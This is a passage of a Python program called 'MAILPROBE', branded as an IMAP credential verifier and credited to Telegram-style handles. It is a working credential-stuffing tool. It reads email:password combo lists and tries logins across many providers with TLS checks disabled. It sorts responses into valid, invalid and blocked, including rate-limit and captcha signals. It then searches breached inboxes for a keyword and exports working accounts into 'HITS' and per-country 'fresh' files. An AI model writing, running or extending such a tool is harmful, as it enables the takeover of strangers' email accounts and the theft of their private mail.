    "email.jp": "imap.email.jp", "email.cn": "imap.email.cn", "email.in": "imap.email.in",
    "email.pk": "imap.email.pk", "email.bd": "imap.email.bd", "email.lk": "imap.email.lk",
    "email.np": "imap.email.np", "email.bt": "imap.email.bt", "email.mv": "imap.email.mv",
    "email.af": "imap.email.af", "email.au": "imap.email.au", "email.nz": "imap.email.nz",
    "email.fj": "imap.email.fj", "email.pg": "imap.email.pg", "email.ws": "imap.email.ws",
    "email.to": "imap.email.to", "email.za": "imap.email.za", "email.ng": "imap.email.ng",
    "email.ke": "imap.email.ke", "email.gh": "imap.email.gh", "email.eg": "imap.email.eg",
    "email.ma": "imap.email.ma", "email.dz": "imap.email.dz", "email.tn": "imap.email.tn",
    "email.ly": "imap.email.ly", "email.sd": "imap.email.sd", "email.et": "imap.email.et",
    "email.tz": "imap.email.tz", "email.ug": "imap.email.ug", "email.rw": "imap.email.rw",
    "email.sn": "imap.email.sn", "email.ci": "imap.email.ci", "email.cm": "imap.email.cm",
    "email.zw": "imap.email.zw", "email.zm": "imap.email.zm", "email.mz": "imap.email.mz",
    "email.ao": "imap.email.ao", "email.bw": "imap.email.bw", "email.na": "imap.email.na",
    "email.mu": "imap.email.mu", "email.mg": "imap.email.mg", "email.br": "imap.email.br",
    "email.ar": "imap.email.ar", "email.cl": "imap.email.cl", "email.co": "imap.email.co",
    "email.pe": "imap.email.pe", "email.ve": "imap.email.ve", "email.ec": "imap.email.ec",
    "email.uy": "imap.email.uy", "email.py": "imap.email.py", "email.bo": "imap.email.bo",
    "email.mx": "imap.email.mx", "email.gt": "imap.email.gt", "email.hn": "imap.email.hn",
    "email.sv": "imap.email.sv", "email.ni": "imap.email.ni", "email.cr": "imap.email.cr",
    "email.pa": "imap.email.pa", "email.do": "imap.email.do", "email.cu": "imap.email.cu",
    "email.ht": "imap.email.ht", "email.jm": "imap.email.jm", "email.tt": "imap.email.tt",
    "email.bs": "imap.email.bs", "email.bb": "imap.email.bb", "email.sa": "imap.email.sa",
    "email.ae": "imap.email.ae", "email.qa": "imap.email.qa", "email.kw": "imap.email.kw",
    "email.bh": "imap.email.bh", "email.om": "imap.email.om", "email.jo": "imap.email.jo",
    "email.lb": "imap.email.lb", "email.sy": "imap.email.sy", "email.iq": "imap.email.iq",
    "email.ir": "imap.email.ir", "email.il": "imap.email.il", "email.ps": "imap.email.ps",
    "email.ye": "imap.email.ye",
}
for _domain, _host in _BULK_MISC.items():
    if _domain not in PROVIDERS:
        PROVIDERS[_domain] = (_host, 993, "ssl")

def resolve_provider(email: str) -> list[tuple[str, int, str]]:
    domain = email.rsplit("@", 1)[-1].lower().strip()
    if domain in PROVIDERS:
        host, port, mode = PROVIDERS[domain]
        return [(host, port, mode)]
    return [(f"imap.{domain}", 993, "ssl"), (f"mail.{domain}", 993, "ssl")]

def provider_count() -> int:
    return len(PROVIDERS)

def is_known(email: str) -> bool:
    return email.rsplit("@", 1)[-1].lower().strip() in PROVIDERS

_SSL_CTX = ssl.create_default_context()
_SSL_CTX.check_hostname = False
_SSL_CTX.verify_mode = ssl.CERT_NONE
try:
    _SSL_CTX.set_ciphers("DEFAULT@SECLEVEL=1")
except ssl.SSLError:
    pass

AUTH_FAIL_RE = (
    "authentication failed", "authenticationfailed", "invalid credentials",
    "invalid login", "invalid password", "invalid user", "invalid username",
    "login failed", "login invalid", "bad credentials", "username or password",
    "incorrect password", "incorrect username", "wrong password", "wrong user",
    "no such user", "user not found", "account disabled", "account locked",
    "account suspended", "account blocked", "unauthorized", "auth error",
    "auth failure", "[auth]", "not authorized", "authenticationerror",
    "protocolerror", "access denied", "authorization failed",
)
BLOCK_RE = (
    "too many", "rate limit", "ratelimit", "throttled", "try again later",
    "temporarily blocked", "ip blacklisted", "blocked by", "suspicious activity",
    "captcha",
)
NET_FAIL_RE = (
    "timed out", "timeout", "etimedout", "econnrefused", "enotfound",
    "ehostunreach", "enetunreach", "econnreset", "econnaborted", "socket",
    "network", "dns", "unreachable", "handshake", "certificate", "ssl", "tls",
    "unexpected eof", "connection refused", "connection reset",
    "connection aborted", "name or service not known", "no route to host",
    "temporary failure", "getaddrinfo",
)

def classify_error(err: Any) -> tuple[str, str]:
    if err is None: return ("ERROR", "unknown")
    raw = getattr(err, "response", None) or getattr(err, "args", None)
    if isinstance(err, BaseException):
        parts = []
        if getattr(err, "response", None): parts.append(str(err.response))
        parts.append(str(err))
        raw = " ".join(p for p in parts if p)
    if isinstance(raw, tuple): raw = " ".join(str(x) for x in raw if x)
    elif not isinstance(raw, str): raw = str(raw) if raw is not None else "unknown"
    msg = " ".join(raw.replace("\r", " ").replace("\n", " ").split())
    low = msg.lower()
    if any(t in low for t in BLOCK_RE): return ("BLOCKED", msg[:120])
    if any(t in low for t in AUTH_FAIL_RE): return ("INVALID", msg[:120])
    if any(t in low for t in NET_FAIL_RE): return ("ERROR", msg[:120])
    if isinstance(err, ssl.SSLError): return ("ERROR", msg[:120])
    if isinstance(err, (socket.timeout, TimeoutError)): return ("ERROR", "timeout")
    if isinstance(err, socket.gaierror): return ("ERROR", "dns")
    return ("INVALID", msg[:120] or "unknown")

def search_inbox(conn: imaplib.IMAP4, keyword: str) -> dict:
    res = {"from": 0, "subject": 0, "total": 0}
    try:
        conn.select("INBOX", readonly=True)
        typ, data = conn.search(None, f'FROM "{keyword}"')
        if typ == "OK" and data and data[0]:
            res["from"] = len(data[0].split())
        typ, data = conn.search(None, f'SUBJECT "{keyword}"')
        if typ == "OK" and data and data[0]:
            res["subject"] = len(data[0].split())
        res["total"] = res["from"] + res["subject"]
    except Exception:
        pass
    return res

def _attempt(email: str, password: str, host: str, port: int, mode: str, keyword: str, timeout: float = TIMEOUT) -> dict:
    started = time.time()
    conn: Optional[imaplib.IMAP4] = None
    try:
        if mode == "ssl":
            conn = imaplib.IMAP4_SSL(host, port, ssl_context=_SSL_CTX, timeout=timeout)
        else:
            conn = imaplib.IMAP4(host, port, timeout=timeout)
            if mode == "starttls": conn.starttls(ssl_context=_SSL_CTX)
        try:
            conn.login(email, password)
        except imaplib.IMAP4.error as auth_err:
            bucket, msg = classify_error(auth_err)
            return {"email": email, "password": password, "host": host, "port": port, "mode": mode, "status": bucket, "info": msg, "elapsed": time.time() - started, "found": 0, "cc": country_for(email)}
        found = search_inbox(conn, keyword) if keyword else {"total": 0}
        try: conn.logout()
        except Exception:
            try: conn.shutdown()
            except Exception: pass
        return {"email": email, "password": password, "host": host, "port": port, "mode": mode, "status": "VALID", "info": f"found={found.get('total',0)}", "elapsed": time.time() - started, "found": found.get("total", 0), "cc": country_for(email)}
    except (socket.timeout, TimeoutError):
        return {"email": email, "password": password, "host": host, "port": port, "mode": mode, "status": "ERROR", "info": "timeout", "elapsed": time.time() - started, "found": 0, "cc": country_for(email)}
    except socket.gaierror:
        return {"email": email, "password": password, "host": host, "port": port, "mode": mode, "status": "ERROR", "info": "dns", "elapsed": time.time() - started, "found": 0, "cc": country_for(email)}
    except Exception as e:
        bucket, msg = classify_error(e)
        return {"email": email, "password": password, "host": host, "port": port, "mode": mode, "status": bucket, "info": msg, "elapsed": time.time() - started, "found": 0, "cc": country_for(email)}
    finally:
        if conn is not None:
            try: conn.shutdown()
            except Exception: pass

def check_combo(email: str, password: str, keyword: str) -> dict:
    candidates = resolve_provider(email)
    last = None
    for idx, (host, port, mode) in enumerate(candidates):
        result = _attempt(email, password, host, port, mode, keyword)
        if result["status"] in ("VALID", "INVALID", "BLOCKED"):
            return result
        last = result
        if idx + 1 >= MAX_FALLBACK: break
    return last or {"email": email, "password": password, "host": "", "port": 0, "mode": "", "status": "ERROR", "info": "no candidate host", "elapsed": 0.0, "found": 0, "cc": country_for(email)}

def _parse_line(line: str) -> Optional[tuple[str, str]]:
    s = line.strip()
    if not s or s.startswith("#"): return None
    for sep in (":", "|", ";", "\t", ","):
        if sep in s:
            email, _, password = s.partition(sep)
            email, password = email.strip(), password.strip()
            if email and password and "@" in email: return (email, password)
            return None
    return None

def load_combos(path: str | Path) -> list[tuple[str, str]]:
    p = Path(path)
    if not p.exists() or not p.is_file(): raise FileNotFoundError(f"not a file: {path}")
    seen, out = set(), []
    with p.open("r", encoding="utf-8", errors="ignore", newline="") as fh:
        for raw in fh:
            parsed = _parse_line(raw)
            if parsed is None: continue
            email, password = parsed
            key = (email.lower(), password)
            if key in seen: continue
            seen.add(key)
            out.append((email, password))
    return out

def load_stats(combos: list[tuple[str, str]]) -> dict:
    total = len(combos)
    known = sum(1 for e, _ in combos if is_known(e))
    domains = {e.rsplit("@", 1)[-1].lower() for e, _ in combos}
    return {"total": total, "known": known, "unknown": total - known, "domains": len(domains)}

class ResultStore:
    def __init__(self, total: int) -> None:
        self._lock = threading.Lock()
        self.total = total
        self.done = self.valid = self.invalid = self.error = self.blocked = self.hits = 0
        self.results: list[dict] = []
        self.valid_hits: list[dict] = []
        self.recent: deque[dict] = deque(maxlen=RECENT_LOG)
        self.recent_valid: deque[dict] = deque(maxlen=RECENT_VALID)
        self.started_at = time.time()
        self._window: deque[tuple[float, int]] = deque(maxlen=30)

    def add(self, result: dict) -> None:
        with self._lock:
            self.done += 1
            status = result.get("status", "ERROR")
            if status == "VALID":
                self.valid += 1
                if result.get("found", 0) > 0: self.hits += 1
                self.valid_hits.append(result)
                self.recent_valid.appendleft(result)
            elif status == "INVALID": self.invalid += 1
            elif status == "BLOCKED": self.blocked += 1
            else: self.error += 1
            self.results.append(result)
            self.recent.appendleft(result)
            self._window.append((time.time(), self.done))

    def snapshot(self) -> dict:
        with self._lock:
            return {"total": self.total, "done": self.done, "valid": self.valid, "hits": self.hits,
                    "invalid": self.invalid, "error": self.error, "blocked": self.blocked,
                    "results": list(self.results), "valid_hits": list(self.valid_hits),
                    "recent": list(self.recent), "recent_valid": list(self.recent_valid),
                    "started_at": self.started_at}

    def rate(self) -> float:
        with self._lock:
            if len(self._window) < 2: return 0.0
            t0, n0 = self._window[0]; t1, n1 = self._window[-1]
            return (n1 - n0) / (t1 - t0) if t1 - t0 > 0 else 0.0

    def eta_seconds(self) -> Optional[float]:
        rate = self.rate()
        if rate <= 0: return None
        with self._lock: return (self.total - self.done) / rate

def _stamp() -> str: return datetime.now().strftime("%Y%m%d_%H%M%S")

def _ensure_outdir() -> Path:
    d = Path(OUTPUT_DIR)
    d.mkdir(parents=True, exist_ok=True)
    return d

def save_all_results(snap: dict) -> list[tuple[str, Optional[Path]]]:
    out: list[tuple[str, Optional[Path]]] = []
    d = _ensure_outdir()
    valid_all = [r for r in snap["valid_hits"]]
    valid_hits = [r for r in valid_all if r.get("found", 0) > 0]

    if valid_all:
        parts = [valid_all[i:i+MAX_LINES_PER_FILE] for i in range(0, len(valid_all), MAX_LINES_PER_FILE)]
        for i, part in enumerate(parts, 1):
            fp = d / f"MIX FRESH Part {i}. @watronsgeteway.txt"
            with fp.open("w", encoding="utf-8") as f:
                f.write(HEADER_LINES)
                for r in part: f.write(f"{r['email']}:{r['password']}\n")
            out.append((f"valid part {i}", fp))

    if valid_hits:
        fp = d / "HITS @watronsgeteway.txt"
        with fp.open("w", encoding="utf-8") as f:
            f.write(HEADER_LINES)
            for r in valid_hits: f.write(f"{r['email']}:{r['password']} | found: {r['found']}\n")
        out.append(("hits", fp))

    by_country = {}
    for r in valid_all:
        by_country.setdefault(r.get("cc", "UNKNOWN"), []).append(r)
    for cc, rows in by_country.items():
        cname = COUNTRY_NAMES.get(cc, cc)
        flag = FLAGS.get(cc, "🏴")
        fp = d / f"[{cname}] BY @watronsgeteway.txt"
        with fp.open("w", encoding="utf-8") as f:
            f.write(HEADER_LINES)
            for r in rows: f.write(f"{r['email']}:{r['password']}\n")
        out.append((f"country {cc}", fp))

    cp = d / f"results_{_stamp()}.csv"
    fields = ["email", "password", "status", "host", "port", "mode", "elapsed", "found", "cc"]
    with cp.open("w", encoding="utf-8", newline="") as fh:
        w = csv.DictWriter(fh, fieldnames=fields, extrasaction="ignore")
        w.writeheader(); w.writerows(snap["results"])
    out.append(("csv", cp))
    return out

_SPINNER_FRAMES = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]
_SPIN_IDX = 0

def _spin() -> str:
    global _SPIN_IDX
    _SPIN_IDX = (_SPIN_IDX + 1) % len(_SPINNER_FRAMES)
    return _SPINNER_FRAMES[_SPIN_IDX]

def _fmt_num(n: float) -> str:
    if n >= 1_000_000: return f"{n/1_000_000:.1f}M"
    if n >= 1_000: return f"{n/1_000:.1f}K"
    return str(int(n))

def _fmt_time(sec: float) -> str:
    if sec < 0 or sec != sec: return "--:--"
    sec = int(sec); m, s = divmod(sec, 60); h, m = divmod(m, 60)
    return f"{h:02d}:{m:02d}:{s:02d}" if h else f"{m:02d}:{s:02d}"

def _short(s: str, n: int) -> str:
    s = "" if s is None else str(s)
    return s if len(s) <= n else s[: n - 1] + "…"

def _status_style(status: str) -> tuple[str, str]:
    return {"VALID": ("✔", "success"), "INVALID": ("✘", "danger"), "ERROR": ("⚠", "warning"), "BLOCKED": ("⛔", "accent")}.get(status, ("·", "dim"))

BANNER = r"""

███╗░░░███╗██╗██╗░░██╗  ██████╗░░█████╗░██╗░░░██╗██╗░░░░░██╗███████╗
████╗░████║██║╚██╗██╔╝  ██╔══██╗██╔══██╗██║░░░██║██║░░░░░██║╚════██║
██╔████╔██║██║░╚███╔╝░  ██████╦╝██║░░██║██║░░░██║██║░░░░░██║░░███╔═╝
██║╚██╔╝██║██║░██╔██╗░  ██╔══██╗██║░░██║██║░░░██║██║░░░░░██║██╔══╝░░
██║░╚═╝░██║██║██╔╝╚██╗  ██████╦╝╚█████╔╝╚██████╔╝███████╗██║███████╗
╚═╝░░░░░╚═╝╚═╝╚═╝░░╚═╝  ╚═════╝░░╚════╝░░╚═════╝░╚══════╝╚═╝╚══════╝
"""

def banner_render() -> RenderableType:
    art = Text(BANNER, style="banner")
    meta = Text.assemble(("IMAP CREDENTIAL VERIFIER", "title"), ("   ·   ", "muted"), (f"v{VERSION}", "primary"), ("   ·   ", "muted"), ("Credits ", "dim"), ("@Bouliizz", "credit"))
    sub = Text.assemble((f"{provider_count():,}", "primary"), (" providers mapped", "dim"), ("   ·   ", "muted"), (f"{WORKERS}", "primary"), (" workers", "dim"), ("   ·   ", "muted"), (f"{TIMEOUT}s", "primary"), (" timeout", "dim"))
    return Panel(Group(Align.center(art), Align.center(meta), Align.center(sub)), box=DOUBLE, border_style="border", padding=(1, 2))

def setup_render(stats: dict, source: str, keyword: str) -> RenderableType:
    grid = Table.grid(padding=(0, 2), expand=True)
    grid.add_column(justify="left", ratio=1, no_wrap=True)
    grid.add_column(justify="right", ratio=1, no_wrap=True)
    grid.add_row(Text.assemble(("SOURCE  ", "dim"), (escape(source), "info")), Text.assemble((f"{stats['total']:,}", "primary"), (" combos", "dim")))
    grid.add_row(Text.assemble(("KNOWN   ", "dim"), (f"{stats['known']:,}", "success"), (" on registry", "dim")), Text.assemble((f"{stats['unknown']:,}", "warning"), (" fallback", "dim")))
    grid.add_row(Text.assemble(("DOMAINS ", "dim"), (f"{stats['domains']:,}", "primary"), (" unique", "dim")), Text.assemble((f"{provider_count():,}", "accent"), (" providers in registry", "dim")))
    grid.add_row(Text.assemble(("KEYWORD ", "dim"), (escape(keyword), "accent")), Text.assemble(("SEARCH  ", "dim"), ("FROM+SUBJECT", "info")))
    return Panel(grid, title="[title]⌁ LOADED[/]", subtitle="[dim]run with ENTER[/]", border_style="border", box=ROUNDED, padding=(0, 2))

def stats_render(snap: dict, rate: float, elapsed: float, eta: Optional[float]) -> RenderableType:
    cells = [("TOTAL", f"{_fmt_num(snap['total'])}", "primary"), ("CHECKED", f"{_fmt_num(snap['done'])}", "info"), ("HITS", f"{snap['hits']:,}", "accent"), ("VALID", f"{snap['valid']:,}", "success"), ("INVALID", f"{snap['invalid']:,}", "danger"), ("ERROR", f"{snap['error']:,}", "warning"), ("RATE", f"{rate:5.1f}/s", "primary"), ("ELAPSED", _fmt_time(elapsed), "info"), ("ETA", _fmt_time(eta) if eta else "--:--", "dim")]
    grid = Table.grid(expand=True)
    for _ in cells: grid.add_column(justify="center", ratio=1)
    head, vals = [], []
    for label, value, style in cells:
        head.append(Text(label, style="dim")); vals.append(Text(value, style=style))
    grid.add_row(*head); grid.add_row(*vals)
    return Panel(grid, box=SIMPLE_HEAD, border_style="border", padding=(0, 1))

def progress_render(snap: dict, rate: float) -> RenderableType:
    done, total = snap["done"], max(1, snap["total"])
    pct = done / total; width = 44; filled = max(0, min(width, int(round(width * pct))))
    bar = Text()
    bar.append("▰" * filled, style="primary"); bar.append("▱" * (width - filled), style="muted")
    bar.append(f"  {pct*100:6.2f}%", style="title"); bar.append("   ", style="dim")
    bar.append(f"{_fmt_num(done)}/{_fmt_num(snap['total'])}", style="info")
    if rate > 0:
        bar.append("   ·   ", style="muted"); bar.append(f"{rate:5.1f}/s", style="primary")
    bar.append(f"   {_spin()}", style="accent")
    return Panel(bar, box=MINIMAL, border_style="border", padding=(0, 1))

def log_render(recent: list[dict]) -> RenderableType:
    t = Table(box=SIMPLE_HEAD, expand=True, show_header=True, header_style="title", padding=(0, 1), show_edge=False)
    t.add_column("·", width=2, justify="center", no_wrap=True)
    t.add_column("TIME", width=8, justify="right", style="dim", no_wrap=True)
    t.add_column("EMAIL", ratio=3, overflow="ellipsis", no_wrap=True)
    t.add_column("PW", ratio=2, overflow="ellipsis", no_wrap=True, style="dim")
    t.add_column("STAT", width=9, justify="center", no_wrap=True)
    t.add_column("ms", width=6, justify="right", style="dim", no_wrap=True)
    t.add_column("CC", width=6, justify="center", style="accent", no_wrap=True)
    t.add_column("HOST", ratio=2, overflow="ellipsis", no_wrap=True, style="muted")
    t.add_column("INFO", ratio=3, overflow="ellipsis", no_wrap=True, style="dim")
    if not recent:
        t.add_row("", "", "[dim]awaiting first result…[/]", "", "", "", "", "", "")
    else:
        for r in recent:
            icon, style = _status_style(r.get("status", "ERROR"))
            t.add_row(Text(icon, style=style), datetime.now().strftime("%H:%M:%S"), Text(r.get("email", ""), style="info"), _short(r.get("password", ""), 24), Text(r.get("status", ""), style=style), f"{r.get('elapsed', 0.0)*1000:.0f}", r.get("cc", "??"), _short(r.get("host", ""), 32), _short(r.get("info", ""), 36))
    return Panel(t, title="[title]⟡ LIVE LOG[/]", border_style="border", box=ROUNDED, padding=(0, 1))

def valid_render(recent_valid: list[dict], count: int) -> RenderableType:
    t = Table(box=SIMPLE, expand=True, show_header=True, header_style="title", padding=(0, 1), show_edge=False)
    t.add_column("EMAIL", ratio=3, overflow="ellipsis", no_wrap=True, style="success")
    t.add_column("PW", ratio=2, overflow="ellipsis", no_wrap=True, style="info")
    t.add_column("CC", width=6, justify="center", style="accent", no_wrap=True)
    t.add_column("FOUND", width=6, justify="right", style="warning", no_wrap=True)
    t.add_column("HOST", ratio=2, overflow="ellipsis", no_wrap=True, style="muted")
    t.add_column("ms", width=6, justify="right", style="dim")
    if not recent_valid:
        t.add_row("[dim]—[/]", "[dim]no hits yet[/]", "", "", "", "")
    else:
        for r in recent_valid[:12]:
            t.add_row(r.get("email", ""), _short(r.get("password", ""), 26), r.get("cc", "??"), f"{r.get('found', 0):,}", _short(r.get("host", ""), 28), f"{r.get('elapsed', 0.0)*1000:.0f}")
    return Panel(t, title=f"[success]✦ VALID HITS  [dim]({count:,})[/]", border_style="success", box=ROUNDED, padding=(0, 1))

def footer_render(running: bool, output_hint: str = "") -> RenderableType:
    left = Text.assemble(("CTRL+C ", "primary"), ("stop", "dim"), ("   ·   ", "muted"), ("CTRL+Q ", "primary"), ("quit", "dim"), ("   ·   ", "muted"), ("CTRL+L ", "primary"), ("clear", "dim"))
    mid = Text.assemble(("STATE ", "dim"), (("RUNNING" if running else "IDLE"), "primary" if running else "dim"))
    right = Text.assemble((output_hint, "dim") if output_hint else ("", ""), ("   ·   ", "muted"), ("@Bouliizz", "credit"))
    grid = Table.grid(expand=True); grid.add_column(justify="left", ratio=1); grid.add_column(justify="center", ratio=1); grid.add_column(justify="right", ratio=1)
    grid.add_row(left, mid, right)
    return grid

def dashboard_render(snap: dict, rate: float, eta: Optional[float], running: bool, output_hint: str = "") -> RenderableType:
    elapsed = snap.get("elapsed", time.time() - snap["started_at"])
    top = Panel(Group(Align.center(Text(BANNER, style="banner")), Align.center(Text.assemble(("MAILPROBE ", "title"), (f"v{VERSION}", "primary"), ("   ·   ", "muted"), ("Credits ", "dim"), ("@Bouliizz", "credit")))), box=DOUBLE, border_style="border", padding=(0, 1))
    body = Group(stats_render(snap, rate, elapsed, eta), progress_render(snap, rate))
    return Group(top, body, log_render(snap.get("recent", [])), valid_render(snap.get("recent_valid", []), snap["valid"]), footer_render(running, output_hint))

def print_error(msg: str) -> None:
    console.print(Panel(Text(msg, style="danger"), box=HEAVY_EDGE, border_style="danger", padding=(0, 2), title="[danger]✖ ERROR[/]"))

def summary_render(snap: dict, elapsed: float, rate: float, paths: list[tuple[str, Optional[Path]]]) -> RenderableType:
    totals = Table.grid(padding=(0, 2), expand=True); totals.add_column(justify="left", ratio=1); totals.add_column(justify="right", ratio=1)
    rows = [("CHECKED", f"{snap['done']:,}/{snap['total']:,}", "info"), ("HITS", f"{snap['hits']:,}", "accent"), ("VALID", f"{snap['valid']:,}", "success"), ("INVALID", f"{snap['invalid']:,}", "danger"), ("ERROR", f"{snap['error']:,}", "warning"), ("BLOCKED", f"{snap['blocked']:,}", "accent"), ("ELAPSED", _fmt_time(elapsed), "primary"), ("RATE", f"{rate:.1f}/s", "primary")]
    for i in range(0, len(rows), 2):
        pair = rows[i:i+2]
        totals.add_row(Text.assemble((f"{pair[0][0]}  ", "dim"), (pair[0][1], pair[0][2])), Text.assemble((f"{pair[1][0]}  ", "dim"), (pair[1][1], pair[1][2])) if len(pair) > 1 else Text(""))
    files = Table.grid(padding=(0, 1)); files.add_column(justify="left", no_wrap=True, style="dim"); files.add_column(justify="left", no_wrap=True, style="success")
    for label, p in paths: files.add_row(f"{label:<12}", str(p) if p else "[muted](skipped)[/]")
    return Panel(Group(Align.center(Text("FINAL SUMMARY", style="title")), Text(""), totals, Text(""), files), box=DOUBLE, border_style="border", padding=(1, 3))

def run(combos: list[tuple[str, str]], source: str, keyword: str) -> tuple[dict, float]:
    total = len(combos); store = ResultStore(total); state = {"running": True}
    output_hint = f"out → {Path(OUTPUT_DIR).resolve()}"
    def render() -> RenderableType:
        snap = store.snapshot()
        return dashboard_render(snap, store.rate(), store.eta_seconds(), state["running"], output_hint)
    interrupted = False; futures: list = []
    with Live(render(), console=console, refresh_per_second=8, screen=False, vertical_overflow="visible") as live:
        live.update(render())
        try:
            with ThreadPoolExecutor(max_workers=WORKERS) as pool:
                futures = [pool.submit(check_combo, e, p, keyword) for e, p in combos]
                for fut in as_completed(futures):
                    try: res = fut.result()
                    except Exception as exc:
                        res = {"email": "?", "password": "?", "host": "", "port": 0, "mode": "", "status": "ERROR", "info": f"{type(exc).__name__}: {exc}"[:120], "elapsed": 0.0, "found": 0, "cc": "UNKNOWN"}
                    store.add(res); live.update(render())
        except KeyboardInterrupt:
            interrupted = True
            for fut in futures: fut.cancel()
            state["running"] = False; live.update(render())
        finally:
            state["running"] = False; live.update(render())
    if interrupted:
        console.print(); console.print(Panel(Text("Interrupted — partial results will be saved.", style="warning"), box=HEAVY_EDGE, border_style="warning", padding=(0, 2)))
    return store.snapshot(), store.rate()

def _sigterm_handler(signum, frame): raise KeyboardInterrupt

def _install_signals() -> None:
    import signal
    for sig_name in ("SIGTERM", "SIGHUP"):
        sig = getattr(signal, sig_name, None)
        if sig is None: continue
        try: signal.signal(sig, _sigterm_handler)
        except (ValueError, OSError): pass

def main() -> None:
    console.clear()
    console.print(banner_render())
    console.print(Panel(Text.assemble(("◆ ", "primary"), ("Drop a combo file or type the full path below.", "dim"), ("\n", ""), ("  Format:  email:password  ", "muted")), title="[title]⟢ INPUT[/]", border_style="border", box=ROUNDED, padding=(0, 2)))
    try:
        raw = console.input("\n  [primary]Enter Path[/] [muted]»[/] ").strip()
    except (KeyboardInterrupt, EOFError):
        console.print("\n[muted]cancelled.[/]"); return
    if not raw: print_error("no path provided"); return
    path = raw.strip().strip('"').strip("'")
    if path.startswith("file://"):
        try:
            from urllib.parse import unquote
            path = unquote(path[7:])
        except Exception: path = path[7:]
    path = os.path.expanduser(path)
    if not os.path.exists(path): print_error(f"file not found → {path}"); return
    if not os.path.isfile(path): print_error(f"not a regular file → {path}"); return
    try:
        keyword = console.input("\n  [primary]Enter Keyword[/] [muted]»[/] ").strip()
    except (KeyboardInterrupt, EOFError):
        console.print("\n[muted]cancelled.[/]"); return
    if not keyword: print_error("keyword required"); return
    with console.status("[primary]reading combos…[/]", spinner="dots"):
        try: combos = load_combos(path)
        except PermissionError: print_error(f"permission denied → {path}"); return
        except UnicodeDecodeError: print_error(f"file is not text → {path}"); return
        except Exception as exc: print_error(f"failed to load → {type(exc).__name__}: {exc}"); return
    if not combos: print_error("no valid combos in file  (format: email:password)"); return
    stats = load_stats(combos)
    console.clear(); console.print(banner_render()); console.print(setup_render(stats, path, keyword)); console.print()
    started = time.time()
    try: snap, rate = run(combos, path, keyword)
    except KeyboardInterrupt:
        console.print(); console.print(Panel(Text("Aborted before completion.", style="warning"), box=HEAVY_EDGE, border_style="warning", padding=(0, 2))); return
    except Exception as exc: print_error(f"engine error → {type(exc).__name__}: {exc}"); return
    elapsed = time.time() - started
    with console.status("[primary]writing exports…[/]", spinner="dots"):
        paths = save_all_results(snap)
    console.print(); console.print(summary_render(snap, elapsed, rate, paths)); console.print()
    console.print(Align.center(Text.assemble(("— ", "muted"), ("MAILPROBE ", "primary"), (f"v{VERSION}", "primary"), ("   ·   ", "muted"), ("Credits ", "dim"), ("@Bouliizz", "credit"))))
    console.print()

if __name__ == "__main__":
    _install_signals()
    try: main()
    except KeyboardInterrupt: console.print("\n[muted]bye.[/]"); sys.exit(0)
    except SystemExit: raise
    except Exception as exc:
        console.print(); print_error(f"fatal → {type(exc).__name__}: {exc}"); sys.exit(1)
    finally:
        try: console.show_cursor(True)
        except Exception: pass
